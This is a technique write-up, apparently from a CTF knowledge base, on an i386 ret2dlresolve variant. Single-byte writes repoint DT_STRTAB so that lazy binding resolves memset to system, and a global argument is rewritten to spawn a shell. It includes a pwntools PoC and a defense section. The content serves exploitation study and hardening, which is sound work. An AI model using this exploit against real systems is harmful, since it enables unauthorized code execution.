---
id: binary-pwn-stack-byte-write-dt-strtab-fake-strtab-memset-system
title: 任意 1 字节写改 DT_STRTAB 低 2 字节指向程序内 'system' 字符串 − 0x44（memset 的 st_name 偏移）：懒绑定把 memset 解析成 system，同时把参数全局写成 '$0' 触发 system('$0')
type: scenario
domain: binary
path: binary/pwn/stack
technique: byte-write-dt-strtab-fake-strtab-memset-to-system
tags:
- pwn
- stack
- i386
- ret2dlresolve
- dt-strtab
- lazy-binding
- byte-write
- partial-relro
- arbitrary-write
- system
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1382
  verified_at: '2026-12-18T22:43:01+08:00'
  notes: 已对照原文与截图(图21,24-27)核对：负下标1字节写 *(v1+0x804B056)=X、DT_STRTAB 值 0x80482f8 改低2字节为 0x9fc8=0x804a00c("system")-0x44、memset st_name=0x44(0x804833c-0x80482f8)、player 写 "$0\0"、main 末尾 memset 解析成 system；PoC 为等价整理，未复跑。
url: /docs/binary/pwn/stack/binary-pwn-stack-byte-write-dt-strtab-fake-strtab-memset-system/
draft: false
kb_aliases:
- 改写 DT_STRTAB 指向已有 system 字符串
- 单字节任意写 ret2dlresolve
- memset 解析成 system
- fake strtab 0x44 st_name
- dt_strtab low bytes patch ret2dlresolve
---

## 一句话结论

游戏程序把玩家输入的数字当数组下标做 `*(v1 + 0x804B056) = X`（X 是可用选项 9 改写的「棋子字符」），负数下标 → 任意 1 字节写（每局最多 9 次）。不起常规 ROP，而是拿它做 ret2dlresolve 的极简版：`.dynamic` 可写（Partial RELRO），把 `DT_STRTAB` 指针（0x0804AF58）的低 2 字节改成 `0x9fc8` → 指向 `0x08049fc8 = 0x0804a00c('system' 字符串) − 0x44`；`0x44` 正是 `memset` 在符号表里的 `st_name` 偏移（0x804833c − 0x80482f8）。这样 main 末尾第一次调用 `memset` 时，动态链接器按 `st_name=0x44` 从伪造 strtab 读出名字 `"system"`，把 `memset@got` 绑成 libc 的 `system`；再用字节写把 `memset(&player, 0, 0x18)` 的第一个参数全局（0x0804B048）改成 `"$0\0"` → `system("$0")` 拿 shell。

## 原理

- **任意 1 字节写**：开局读取移动输入 `v1 = input_num()`；`if (v1 == 9) { read(0, &buf, 4); X = buf; play(); }`，否则 `*(v1 + 0x804B056) = char X;`（X 默认 `'X'`，可用选项 9 的 4 字节读改写）。`v1` 可为负 → 写地址 = `0x804B056 + v1`，配合 9 的循环最多 9 次任意字节写。原文另提示：`player` 每轮取反（1 / −1 交替），要按轮次安排写入（脚本用「奇数轮」）。
- **lazy binding 的解析路径**：main 末尾执行 `memset(&player, 0, 0x18)`——`memset` 是 PLT 项，第一次调用会走 `_dl_runtime_resolve` → `_dl_fixup`：按 relocation 的 symbol index 取 `sym = &dynsym[idx]`，`st_name` 是相对 `DT_STRTAB` 的偏移，`_dl_lookup_symbol_x(strtab + st_name, ...)` 用该字符串在 libc 里查符号。`link_map->l_info[DT_STRTAB]` 的 `d_ptr` 是从 `.dynamic` 里的 `DT_STRTAB` 条目读的——Partial RELRO 下 `.dynamic` 仍可写。
- **st_name = 0x44**：gdb/readelf 看原 strtab 基址 `0x080482f8`，`search "memset"` 命中 `0x0804833c` → `0x0804833c − 0x080482f8 = 0x44`。
- **程序自带 "system" 字符串**：`search "system"` 在 bin 里找到 `0x0804a00c` 的 ASCII `system`（别处代码用到的字面量）。取 `fake_strtab = 0x0804a00c − 0x44 = 0x08049fc8` → 于是 `fake_strtab + st_name(0x44)` 正好是 `"system"`。只需把 `DT_STRTAB` 的 `d_ptr` 低 2 字节从 `0x82f8` 改成 `0x9fc8`（高 2 字节同为 0x0804），2 次字节写。
- **解析结果**：`_dl_fixup` 用 `"system"` 查 libc 得到 `system` 地址，回填到 `memset` 的 GOT 槽（`r_offset` 由 reloc 决定）→ 之后 `call memset` 实为 `call system`。
- **给 system 递参**：调用处为 `memset(&player, 0, 0x18)`，首参是全局 `player` 的地址 `0x0804B048`。把该全局 3 字节改成 `"$0\0"`（写 `0x24` `0x30` `0x00`）→ `system("$0")`。`$0` 在 sh 里指当前 shell 名（也可写 `"sh\0"`），同样能拿 shell。
- **为什么不直接 GOT 覆写**：GOT 里 `memset` 尚未解析（还是 PLT 槽），直接写 GOT 也未必需要；关键是利用「解析名可被 DT_STRTAB 改」的通用 ret2dlresolve 思路，这次把伪造 strtab 直接指到程序已有的 `system` 字符串上，省掉在 bss 布表。

## 触发条件

- `.dynamic` 可写（Partial/No RELRO）且 lazy binding 生效（没开 `BIND_NOW`）；二进制 No PIE（地址固定）。
- 存在任意字节写（或能写 2 字节以上）原语：本例为「输入当数组下标 + 字符当写入值」的负下标写法；写次数够（≤9 次）。
- 程序可读数据里自带 `"system"`（或别的目标函数名）字符串，且其地址 `− st_name` 与 `DT_STRTAB` 原值高 2 字节一致（只需改低 2 字节）。
- 被解析函数的调用首参可控（或至少首参指向的字符串可控）：本例 `memset(&player, 0, 0x18)` 的 `player` 是全局可写缓冲。
- 能在解析触发前完成字节写（并注意交替轮次的写入时机）。

## 利用步骤

1. readelf/gdb 确认：`.dynamic` 中 `DT_STRTAB` 条目地址（本例 0x0804AF58）与值（0x080482f8）；lazy binding 未关闭。
2. `search "memset"` 找到 strtab 中的 memset 串，减 strtab 基址得 `st_name = 0x44`；`search "system"` 找程序里已有 `system` 字符串地址（0x0804a00c）；算 `fake_strtab = system_str − 0x44 = 0x08049fc8`。
3. 用任意字节写把 `DT_STRTAB` 值低 2 字节改为 `0xc8 0x9f`（即 0x08049fc8）。
4. 用字节写把 `player` 全局（0x0804B048）写成 `"$0\0"`（0x24 0x30 0x00）或 `"sh\0"`。
5. 剩余轮次写无关处（原 exp 写 bss+0x100 三次）把循环走完/退出；程序走到 main 末尾 `memset(&player, 0, 0x18)` → 实为 `system("$0")` → shell。
6. 原 exp 的 `change(addr, value)`：先发 `9` 进入改字符分支并送 `value`（1 字节，作为 X），再送 `offset = addr − 0x804B056`；注意两个 you_play 之间交替的时序按原脚本安排。

## PoC

```python
from pwn import *
context(arch='i386', os='linux')
p = process('./chall')                  # 原题远程地址略
elf = ELF('./chall')

def change(addr, value):
    offset = addr - 0x804B056
    p.recvuntil(b"\nInput move (9 to change flavor): "); p.sendline(b"9")
    p.send(value)                                    # 设为 flavor 字符 X
    p.recvuntil(b"\nInput move (9 to change flavor): "); p.sendline(str(offset).encode())

player  = 0x0804B048
STRTAB  = 0x0804AF58

p.recvuntil(b"Play (1)st or (2)nd? "); p.sendline(b"1")

change(player,       b'\x00')
change(player,       b'\x24')      # '$'
change(STRTAB,       b'\xc8')      # DT_STRTAB 低字节 -> 0xc8
change(player + 1,   b'\x30')      # '0'
change(STRTAB + 1,   b'\x9f')      # DT_STRTAB 次字节 -> 0x9f  => 0x08049fc8
change(player + 2,   b'\x00')      # '$0\0'

# 原 exp 的 3 次无关写，用来走满 9 轮循环
change(0x0804B156, b'\x00'); change(0x0804B156, b'\x00'); change(0x0804B156, b'\x00')

p.interactive()
```

说明：`0x804B056`（数组基准）、`0x804B048`（player 全局）、`STRTAB=0x804AF58`、`st_name=0x44`、`system_str=0x804a00c` 都是原题二进制的实测值；`change` 里 `send(value)` 与随后 `sendline(str(offset))` 的字节流是按原 exp 的写法（原 exp 用 `sd(value)` 后 `sd(str(offset))`）。原 exp 的轮次（0~5 交替、6~8 走完）在注释里标了「奇数轮次修改」。

## 变体与关联

- **ret2dlresolve 家族**：[[binary-pwn-stack-ret2dlresolve-no-relro-dystrtab]]（栈溢出 + 改 DT_STRTAB 到 bss 伪造 strtab）、[[binary-pwn-stack-ret2dlresolve-heap-arbitrary-write-dystrtab]]、[[binary-pwn-stack-ret2dlresolve-partial-relro-32-fake-reloc]]、[[binary-pwn-stack-ret2dlresolve-fake-rela-dynsym-dynstr-versym-bypass]]。
- **单字节任意写利用**：[[binary-pwn-single-byte-arbitrary-write-lazy-binding-dt-debug-fsop]]、[[binary-pwn-single-byte-code-patch-leave-to-push-rcx-loop]]。
- **变体**：若 bin 里没有 `system` 字符串，可把 fake strtab 指到 bss 上自己写 `"system"`（需要先有写 bss 的原语）；st_name 偏移依被解析函数而定（如 `read`/`free`）；若 Full RELRO 则 .dynamic 只读，该路不通。
- **边界**：没有可用的 st_name 命中、或 DT_STRTAB 高 2 字节与目标串不一致需多写字节、或循环次数不够写 2+3 字节时，要换利用面。

## 检测与防御

- **构建**：Full RELRO（`-z relro -z now`，同时 BIND_NOW 绑死所有符号）使 `.dynamic`/GOT 只读，阻断本类改写；PIE 提高地址未知度。
- **代码**：数组下标必须做「无符号 + 上下界」校验（`if ((unsigned)v1 >= n) ...`），不能只做单边判断；不要用可被输入改写的「字符值」当写入内容。
- **检测/审计**：关注 `.dynamic`/`DT_STRTAB` 段被改写（可写段内 `.dynamic` 页的写入告警）、以及「解析出的符号名与调用名不符」的迹象（如 memset 被解析成 system）；审计时可看是否有 `search "system"` 这类字符串在二进制里存在。
